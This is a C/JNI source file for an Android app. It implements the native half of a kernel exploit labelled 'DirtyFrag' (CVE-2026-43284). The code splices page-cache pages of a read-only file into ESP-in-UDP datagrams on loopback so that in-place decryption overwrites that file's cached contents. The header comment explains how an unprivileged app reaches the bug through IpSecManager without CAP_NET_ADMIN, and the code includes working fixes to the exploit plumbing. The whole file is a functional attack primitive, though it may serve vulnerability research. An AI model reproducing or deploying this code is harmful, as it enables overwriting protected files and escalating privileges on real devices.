/*
 * DirtyFrag probe (CVE-2026-43284): one ESP-in-UDP datagram whose ciphertext is
 * a *page-cache page of a file we only opened read-only*.
 *
 * Why this is an app-only primitive: the Security Association is installed by
 * the framework, not by us.  IpSecManager.buildTransportModeTransform() asks
 * netd/system_server to install it on loopback, and IpSecManager also owns the
 * UDP-encapsulation socket.  The app itself never needs CAP_NET_ADMIN -- which
 * is the whole point, because untrusted_app and shell both lack it and it is
 * outside their capability bounding sets.
 *
 * Layout of the 40-byte UDP payload (upstream exp.c:117):
 *      SPI(4) | Seq(4) | IV(16) | ciphertext(16)
 * The ciphertext is the file's current 16 bytes, spliced straight out of the
 * page cache, so the skb carries a foreign page as a frag.  The receive path
 * then decrypts in place (that is the bug) and the plaintext lands in the page
 * cache of a file we cannot write.
 *
 * The IV is computed on the Java side (javax.crypto does the AES block), so
 * this file stays a pure "put these bytes on the wire" helper.
 */
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <jni.h>
#include <netinet/in.h>
#include <stdint.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/uio.h>
#include <unistd.h>

#define TAG "GhostLockDF"

#include <android/log.h>
#define LOGI(...) __android_log_print(ANDROID_LOG_INFO, TAG, __VA_ARGS__)
#define LOGE(...) __android_log_print(ANDROID_LOG_ERROR, TAG, __VA_ARGS__)

/* One datagram: header from user memory, ciphertext from the file's page. */
static int send_one(int sk, int file_fd, off_t off, const uint8_t hdr[24]) {
    int p[2];
    if (pipe(p) < 0) return -10;

    struct iovec iov = { .iov_base = (void *) hdr, .iov_len = 24 };
    if (vmsplice(p[1], &iov, 1, SPLICE_F_GIFT) != 24) {
        LOGE("vmsplice: %s", strerror(errno));
        close(p[0]); close(p[1]);
        return -11;
    }
    // off64_t, NOT off_t.  bionic's splice() takes off64_t*; on armeabi-v7a
    // off_t is 32-bit, so passing &off_t hands the kernel 8 bytes where 4 of
    // them are stack garbage -- measured as splice() -> EINVAL (garbage offset)
    // or n=0 (accidental EOF) for every file, which read like a filesystem that
    // cannot splice.  Caught by building the same call as a standalone binary
    // and watching the compiler warn about incompatible pointer types.
    off64_t o = (off64_t) off;
    if (splice(file_fd, &o, p[1], NULL, 16, SPLICE_F_MOVE) != 16) {
        LOGE("splice file->pipe: %s", strerror(errno));
        close(p[0]); close(p[1]);
        return -12;
    }
    ssize_t n = splice(p[0], NULL, sk, NULL, 40, 0);
    close(p[0]); close(p[1]);
    if (n != 40) {
        LOGE("splice pipe->udp: %zd (%s)", n, strerror(errno));
        return -13;
    }
    return 0;
}

JNIEXPORT jint JNICALL
Java_io_github_ghostlock_dace_DirtyFrag_nativeSendEsp(
        JNIEnv *env, jclass cls, jint encap_port, jint spi, jint sender_port,
        jstring path, jint offset, jint seq, jbyteArray iv) {
    (void) cls;
    const char *p = (*env)->GetStringUTFChars(env, path, NULL);
    if (p == NULL) return -1;
    jsize ivlen = (*env)->GetArrayLength(env, iv);
    if (ivlen != 16) {
        (*env)->ReleaseStringUTFChars(env, path, p);
        return -2;
    }
    jbyte *ivb = (*env)->GetByteArrayElements(env, iv, NULL);

    int file_fd = open(p, O_RDONLY | O_CLOEXEC);
    if (file_fd < 0) {
        LOGE("open %s: %s", p, strerror(errno));
        (*env)->ReleaseByteArrayElements(env, iv, ivb, JNI_ABORT);
        (*env)->ReleaseStringUTFChars(env, path, p);
        return -3;
    }

    int sk = socket(AF_INET, SOCK_DGRAM, 0);
    if (sk < 0) {
        LOGE("socket: %s", strerror(errno));
        close(file_fd);
        (*env)->ReleaseByteArrayElements(env, iv, ivb, JNI_ABORT);
        (*env)->ReleaseStringUTFChars(env, path, p);
        return -4;
    }
    int one = 1;
    setsockopt(sk, SOL_SOCKET, SO_REUSEADDR, &one, sizeof one);

    struct sockaddr_in src;
    memset(&src, 0, sizeof src);
    src.sin_family = AF_INET;
    src.sin_port = htons((uint16_t) sender_port);
    src.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (bind(sk, (struct sockaddr *) &src, sizeof src) < 0)
        LOGI("bind :%d failed: %s (continuing)", sender_port, strerror(errno));

    struct sockaddr_in dst;
    memset(&dst, 0, sizeof dst);
    dst.sin_family = AF_INET;
    dst.sin_port = htons((uint16_t) encap_port);
    dst.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (connect(sk, (struct sockaddr *) &dst, sizeof dst) < 0) {
        LOGE("connect :%d: %s", encap_port, strerror(errno));
        close(sk); close(file_fd);
        (*env)->ReleaseByteArrayElements(env, iv, ivb, JNI_ABORT);
        (*env)->ReleaseStringUTFChars(env, path, p);
        return -5;
    }

    uint8_t hdr[24];
    uint32_t a_spi = htonl((uint32_t) spi);
    uint32_t a_seq = htonl((uint32_t) seq);
    memcpy(hdr + 0, &a_spi, 4);
    memcpy(hdr + 4, &a_seq, 4);
    memcpy(hdr + 8, ivb, 16);

    int rc = send_one(sk, file_fd, (off_t) offset, hdr);

    close(sk);
    close(file_fd);
    (*env)->ReleaseByteArrayElements(env, iv, ivb, JNI_ABORT);
    (*env)->ReleaseStringUTFChars(env, path, p);
    if (rc == 0) LOGI("sent spi=%u encap=%d sender=%d off=%d", (unsigned) spi,
                      encap_port, sender_port, offset);
    return rc;
}
